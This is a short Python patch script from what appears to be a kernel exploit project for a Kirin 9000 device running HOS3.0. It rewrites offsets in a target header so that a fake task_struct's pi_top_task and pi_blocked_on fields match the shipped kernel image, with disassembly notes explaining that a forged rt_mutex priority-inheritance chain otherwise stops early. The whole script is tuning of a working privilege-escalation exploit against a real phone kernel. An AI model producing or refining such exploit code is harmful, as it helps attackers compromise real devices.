p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\targets\nop-an00-HOS3.0\target.h'
s = open(p, encoding='utf-8').read()

old = """#define FAKE_TASK_PI_LOCK_OFF 0x8d4
#define FAKE_TASK_PI_WAITERS_OFF 0x8e8
#define FAKE_TASK_PI_TOP_TASK_OFF 0x900
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8f8"""
new = """#define FAKE_TASK_PI_LOCK_OFF 0x8d4
#define FAKE_TASK_PI_WAITERS_OFF 0x8e8
/* rt_mutex_adjust_prio_chain() head (shipped Image):
 *   add x28,x19,#0x8d4        -> pi_lock
 *   ldr x27,[x19,#0x900]      -> waiter = task->pi_blocked_on
 *   ldr x8,[x27,#0x38]        -> waiter->lock, compared with the lock argument
 * so pi_blocked_on == 0x900 and pi_top_task (right after the rb_root_cached)
 * == 0x8f8.  Getting these two swapped makes the fake chain stop early. */
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8f8
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x900"""
assert old in s
s = s.replace(old, new, 1)

# TASK_PI_* are the same fields on the real task_struct
s = s.replace("""#define TASK_PI_TOP_TASK_OFF 0x900""", """#define TASK_PI_TOP_TASK_OFF 0x8f8""")
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('pi_top_task/pi_blocked_on swapped to the measured layout')
